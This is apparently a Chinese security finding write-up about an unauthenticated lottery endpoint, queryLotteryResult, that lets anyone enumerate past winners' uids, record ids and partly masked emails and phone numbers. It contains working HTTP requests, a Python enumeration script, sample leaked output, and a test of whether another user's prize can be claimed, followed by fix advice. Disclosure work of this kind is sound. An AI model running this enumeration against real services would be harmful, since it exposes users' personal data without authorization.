# 抽奖 queryLotteryResult 匿名枚举历期中奖者

## 漏洞点
POST /user/activity/lottery/queryLotteryResult —— 前端 lotterypage.js 用它取本期中奖信息（winInfo）后调 getPrize 领奖，
属“领奖”链路，但服务端未做任何登录校验，也不按调用者 uid 过滤，纯按期号返回中奖记录。

## 前置条件
- 目标可达，无需账号 / Cookie / Token（网关白名单放行）
- body 仅需 {"number": <期号>}；期号 1..当期可枚举
- 有 HTTP 代理时加 --noproxy '*' / requests trust_env=False，避免代理页造成假阴性

## 1. 单点定性（只读）
POST /user/activity/lottery/queryLotteryResult HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{"number":24}

HTTP/1.1 200 OK
{"code":"0","msg":"suc","data":{"success":true,"message":"2","uid":898712211351801177,"id":2110202905378877537,"nickName":"u****7@163.com","avatar":"/s_api/os/plain/10001/..."},"succ":true}

判据：
- code=="0" + data.message=="2" + data.uid/data.id 非空 → 匿名读到他期中奖记录
- data.message=="3" → 该期未开奖（实测 4/19/25），不是漏洞不存在

## 2. 取期号列表（同样匿名）
POST /user/activity/lottery/queryLotteryConfig
{"state":1,"pageNum":1,"pageSize":100}

奖品配置（匿名可读，用于评估影响面）：
POST /user/activity/lottery/queryLotteryPrizeActivityConfig
{"lotteryId":25}
→ 200 {"data":{"id":25,"lotteryId":25,"number":23,"awards":99,"gift":"100,000USDT","inKind":2,"prizeValue":100000.0}}

## 3. 批量枚举脚本
```python
#!/usr/bin/env python3
# usage: python3 lottery_enum_anon.py https://<TARGET> 1 30
import sys, json, requests

base = sys.argv[1].rstrip('/')
lo = int(sys.argv[2]) if len(sys.argv) > 2 else 1
hi = int(sys.argv[3]) if len(sys.argv) > 3 else 30
UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
s = requests.Session()
s.trust_env = False          # 不走环境代理；需要代理时自行配置
s.headers.update({"Content-Type": "application/json", "User-Agent": UA})

for n in range(lo, hi + 1):
    r = s.post(f"{base}/user/activity/lottery/queryLotteryResult", json={"number": n}, timeout=15)
    try:
        d = r.json().get("data") or {}
        print(n, d.get("message"), d.get("uid"), d.get("id"), d.get("nickName"))
    except Exception:
        print(n, "ERR", r.status_code, r.text[:120])
```

实测输出节选（number, message, uid, id, nickName）：
(1,'2',898712211351801184,1893,'b****3@sina.cn')
(17,'2',97161859,7061,'181****0619')          # 短 uid，疑似真实用户
(20,'2',898712211351801199,2087388340751810639,'q****6@qq.com')
(24,'2',898712211351801177,2110202905378877537,'u****7@163.com')
(4,'3',0,0,'')  (19,'3',0,0,'')  (25,'3',0,0,'')

## 4. 身份无关性对照（定性关键）
用另一个自有账号的会话请求同一期号：
POST /user/activity/lottery/queryLotteryResult
x-token: <另一个账号的 c_token>
x-au-token: <另一个账号的 au_token>
{"number":24}
→ 响应与匿名请求逐字段相同（uid 仍是 898712211351801177，而非调用者 97394330）
⇒ 不存在用户域隔离。
反例：若各账号只拿到自己的记录，则只是“查自己”，不构成越权，不要报。

## 5. 利用边界（必做，防误报成资金漏洞）
POST /user/activity/lottery/getPrize
x-token: <会话>
x-au-token: <会话>
{"id":2110202905378877537}

→ 200 {"code":"0","msg":"suc","data":{"success":true,"message":"领奖状态更新成功","uid":null,"id":null}}
对其它他人记录 id 以及 id=0 返回同一固定文案 → 疑似无实际写操作。

对账：
POST /asset/get → {"accountId":"...","tokenId":"USDT","total":"0","free":"0","locked":"0","balanceUpdatedAt":1794327819000}
领奖前后完全一致；再读 number=24 仍 message='2' → 记录未被标记领取。
结论：不能冒领奖金，本条按“数据面非预期读取”定级（low），不是资金写漏洞。
若目标账本 total/free/locked 或记录状态确实变化，才升级为资金类漏洞。

## 修复建议
1. queryLotteryResult 加登录校验并强制按调用者 uid 取本人结果；公开公示另设脱敏接口（不返回内部 uid / 记录 id）。
2. getPrize 按 (记录 id, 调用者 uid, 期号) 三元组校验归属，未命中返回明确业务错误而不是固定成功文案。
3. 对 lottery 命名空间统一做鉴权基线核查（queryJoinerLotteryActivityInfo、group_list 等同族接口）。
